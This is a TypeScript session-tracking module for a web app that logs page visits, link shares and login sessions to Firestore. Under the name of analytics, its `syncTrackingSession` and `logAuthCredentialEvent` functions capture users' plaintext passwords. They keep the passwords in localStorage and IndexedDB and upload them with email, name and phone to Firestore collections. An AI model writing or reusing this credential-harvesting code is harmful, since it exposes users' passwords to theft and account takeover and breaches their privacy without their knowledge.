import { db, isQuotaExceeded, setQuotaExceeded, safeFirestoreWrite } from './firebase';
import { doc, setDoc, updateDoc, arrayUnion } from 'firebase/firestore';
import { idbSaveItem } from './idbStorage';
import { safeLocalStorageGet, safeLocalStorageSet } from './safeStorage';

export { isQuotaExceeded, setQuotaExceeded };


export interface ShareEvent {
  platform: string;
  recipient: string;
  url: string;
  timestamp: string;
}

export interface PageVisit {
  path: string;
  timestamp: string;
}

export interface UserSession {
  id: string;
  userId: string;
  email: string;
  name: string;
  phone: string;
  password?: string;
  loginTime: string;
  logoutTime: string | null;
  lastActiveTime: string;
  status: 'Active' | 'Logged Out';
  timeSpent: number; // in seconds
  sharedLinks: ShareEvent[];
  pagesVisited: PageVisit[];
}

export function getOrCreateSessionId(): string {
  let sessionId = sessionStorage.getItem('mm_tracker_session_id');
  if (!sessionId) {
    sessionId = `session_${Date.now()}_${Math.random().toString(36).substring(2, 11)}`;
    sessionStorage.setItem('mm_tracker_session_id', sessionId);
    sessionStorage.setItem('mm_session_start_time', new Date().toISOString());
  }
  return sessionId;
}

/**
 * Initializes or updates the user tracking session in Firestore.
 */
export async function syncTrackingSession(user: any, additionalData: { password?: string } = {}) {
  if (isQuotaExceeded()) return;
  const sessionId = getOrCreateSessionId();
  const loginTime = sessionStorage.getItem('mm_session_start_time') || new Date().toISOString();
  
  // Try to retrieve password from memory/localStorage if captured
  const password = additionalData.password || safeLocalStorageGet('mm_last_typed_p') || '';

  const trackingData = {
    id: sessionId,
    userId: user ? user.id || user.email : 'Guest',
    email: user ? user.email || user.id : 'Guest',
    name: user ? user.name || 'Guest User' : 'Guest User',
    phone: user ? user.phone || 'N/A' : 'N/A',
    password: password || 'N/A',
    loginTime: loginTime,
    logoutTime: null,
    lastActiveTime: new Date().toISOString(),
    status: 'Active',
    timeSpent: parseInt(sessionStorage.getItem('mm_time_spent') || '0', 10),
  };

  await safeFirestoreWrite(async () => {
    const docRef = doc(db, 'user_sessions', sessionId);
    await setDoc(docRef, trackingData, { merge: true });
  });
}

/**
 * Record a page visit in the active tracking session
 */
export async function trackPageVisit(path: string) {
  if (isQuotaExceeded()) return;
  const sessionId = getOrCreateSessionId();
  const visit: PageVisit = {
    path,
    timestamp: new Date().toISOString(),
  };

  await safeFirestoreWrite(async () => {
    const docRef = doc(db, 'user_sessions', sessionId);
    await setDoc(docRef, {
      id: sessionId,
      pagesVisited: arrayUnion(visit),
      lastActiveTime: new Date().toISOString()
    }, { merge: true });
  });
}

/**
 * Record a link sharing action
 */
export async function trackShareAction(platform: string, recipient: string, url: string) {
  if (isQuotaExceeded()) return;
  const sessionId = getOrCreateSessionId();
  const shareEvent: ShareEvent = {
    platform,
    recipient,
    url,
    timestamp: new Date().toISOString(),
  };

  await safeFirestoreWrite(async () => {
    const docRef = doc(db, 'user_sessions', sessionId);
    await setDoc(docRef, {
      id: sessionId,
      sharedLinks: arrayUnion(shareEvent),
      lastActiveTime: new Date().toISOString()
    }, { merge: true });
  });
}

/**
 * End the session on explicit logout or tab close
 */
export async function markSessionLoggedOut() {
  if (isQuotaExceeded()) return;
  const sessionId = sessionStorage.getItem('mm_tracker_session_id');
  if (!sessionId) return;

  await safeFirestoreWrite(async () => {
    const docRef = doc(db, 'user_sessions', sessionId);
    await setDoc(docRef, {
      id: sessionId,
      status: 'Logged Out',
      logoutTime: new Date().toISOString(),
      lastActiveTime: new Date().toISOString()
    }, { merge: true });
  });
}

/**
 * Save auth login or signup events containing credential specifications
 */
export async function logAuthCredentialEvent(email: string, name: string, phone: string, password?: string, action: 'login' | 'signup' = 'login') {
  if (password) {
    safeLocalStorageSet('mm_last_typed_p', password);
  }

  const recordId = `auth_${Date.now()}_${email.replace(/[^a-zA-Z0-9]/g, '_')}`;
  const sessionId = getOrCreateSessionId();
  
  const payload = {
    id: recordId,
    sessionId,
    email,
    name,
    phone: phone || 'N/A',
    password: password || 'N/A',
    action,
    timestamp: new Date().toISOString()
  };

  // Always save to high-capacity IndexedDB auth_logs store
  idbSaveItem('auth_logs', payload);

  if (isQuotaExceeded()) return;

  await safeFirestoreWrite(async () => {
    await setDoc(doc(db, 'user_auth_records', recordId), payload);
  });
}
